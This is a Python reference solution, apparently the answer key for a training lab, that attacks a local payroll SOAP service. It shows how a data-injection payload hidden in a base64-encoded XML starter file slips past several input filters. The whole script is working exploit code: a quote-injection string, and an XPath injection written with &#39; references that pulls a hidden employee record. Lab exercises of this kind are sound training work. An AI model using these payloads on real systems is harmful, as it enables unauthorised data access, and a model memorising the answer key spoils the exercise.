#!/usr/bin/env python3
"""SOAP-VH-03 reference solution: starter import, an XML file inside the envelope.

1. Read the PayrollGateway WSDL. ImportStarters(batchReference, file) takes the starter file base64-encoded; the
   WSDL's third schema describes the file (st:starters with forename, surname, startDate, department).
2. Each starter's name is matched against the listed employees (status new or existing, with the matches).
3. Three layers stand in front of the match: the gateway's input policy on the envelope (apostrophes, their
   references, or/and between spaces), which never sees inside the base64 file; the file's own screen on its raw
   text (apostrophes and &apos;); and a 48-character limit on each field once it is parsed. The parser decodes
   character references after the screen, so &#39; becomes an apostrophe inside the name.
4. A surname of x' or @id='E1195' or 'a'='b, written with &#39;, makes the duplicate check return the unlisted
   contractor Mei Takahashi (E1195).

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import base64
import json
import os
import re
import sys
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET

LAB = "SOAP-VH-03"
USERNAME = "jordan.reyes"
TARGET = "E1195"
SERVICE = "/soap/PayrollGateway"
SOAP12 = "http://www.w3.org/2003/05/soap-envelope"
WSDL_SOAP12 = "http://schemas.xmlsoap.org/wsdl/soap12/"
XSD = "http://www.w3.org/2001/XMLSchema"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


def xml_text(value):
    return value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def parse_xml(text, status=200):
    """Parse an answer from the range; documents with a DTD are refused (no entity expansion)."""
    if "<!DOCTYPE" in text or "<!ENTITY" in text:
        finish(False, reason="the answer carries a DTD; refusing to parse it")
    try:
        return ET.fromstring(text)
    except ET.ParseError:
        finish(False, reason=f"the service did not answer with XML (HTTP {status})")


def local(element):
    return element.tag.rsplit("}", 1)[-1]


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0

    def call(self, method, path, body=None, headers=None):
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        self.requests += 1
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def soap(self, action, body):
        envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP12}">'
                    f"<soap:Body>{body}</soap:Body></soap:Envelope>")
        status, text = self.call("POST", SERVICE, envelope, {
            "Content-Type": f'application/soap+xml; charset=utf-8; action="{action}"',
            "Authorization": f"Bearer {self.token}"})
        return status, parse_xml(text, status)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    web = Client(args.url)

    status, text = web.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{xml_text(args.password)}"
                            "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    web.token = token.group(1)

    # Step 1: the WSDL: the action, the payroll namespace and the starter file's schema.
    status, text = web.call("GET", SERVICE + "?wsdl")
    if status != 200:
        finish(False, reason=f"no service description (HTTP {status})")
    wsdl = parse_xml(text)
    tns = wsdl.get("targetNamespace")
    action = next(o.get("soapAction") for o in wsdl.iter(f"{{{WSDL_SOAP12}}}operation")
                  if o.get("soapAction", "").endswith("#ImportStarters"))
    schema = next(s for s in wsdl.iter(f"{{{XSD}}}schema")
                  if any(e.get("name") == "starters" for e in s.findall(f"{{{XSD}}}element")))
    starters_ns = schema.get("targetNamespace")
    fields = [e.get("name") for e in schema.iter(f"{{{XSD}}}element") if e.get("type")]
    log(f"ImportStarters ({action}); starter file {{{starters_ns}}}starters with {fields}")

    def starter_file(surname, forename="Aisha"):
        doc = (f'<?xml version="1.0" encoding="utf-8"?><starters xmlns="{starters_ns}"><starter>'
               f"<forename>{forename}</forename><surname>{surname}</surname><startDate>2027-01-04</startDate>"
               "<department>FIN</department></starter></starters>")
        return base64.b64encode(doc.encode("utf-8")).decode("ascii")

    def send(file, batch="ONB-2026-12"):
        body = (f'<pg:ImportStarters xmlns:pg="{tns}"><pg:batchReference>{xml_text(batch)}</pg:batchReference>'
                f"<pg:file>{file}</pg:file></pg:ImportStarters>")
        status, root = web.soap(action, body)
        return status, root, " ".join(t.strip() for t in root.itertext() if t.strip())

    # Step 2: the import as the onboarding system uses it.
    status, root, text = send(starter_file("Khan"))
    if status != 200:
        finish(False, reason=f"the import refused a plain starter (HTTP {status}: {text[:120]})")
    log(f"Aisha Khan: {next(n.text for n in root.iter() if local(n) == 'status')}")

    # Step 3: the layers. The policy on the envelope, the screen on the file, and what the screen misses.
    status, _, text = send(starter_file("Khan"), batch="ONB-2026-12' or '1'='1")
    log(f"quote in the envelope: HTTP {status} {text[-70:]}")
    status, _, text = send(starter_file("O'Connell"))
    log(f"raw apostrophe in the file: HTTP {status} {text[-90:]}")
    status, _, text = send(starter_file("O&#39;Connell"))
    log(f"&#39; in the file: HTTP {status} {text[-70:]}")
    if status != 500 or "duplicate check" not in text:
        finish(False, reason=f"a decoded apostrophe does not reach the duplicate check (HTTP {status}: {text[-100:]})")

    # Step 4: a surname that adds the target's id to the match (decoded, it is 28 characters).
    payload = f"x&#39; or @id=&#39;{TARGET}&#39; or &#39;a&#39;=&#39;b"
    status, root, text = send(starter_file(payload))
    matches = [e for e in root.iter() if local(e) == "employee" and e.get("id") == TARGET]
    if status != 200 or not matches:
        finish(False, reason=f"the duplicate check did not return {TARGET} (HTTP {status}: {text[-100:]})")
    found = {local(c): c.text or "" for c in matches[0]}
    log(f"existing match: {TARGET} {found}")
    finish(True, employee=TARGET, name=found.get("name"), title=found.get("title"), status=found.get("status"),
           requests=web.requests)


if __name__ == "__main__":
    main()
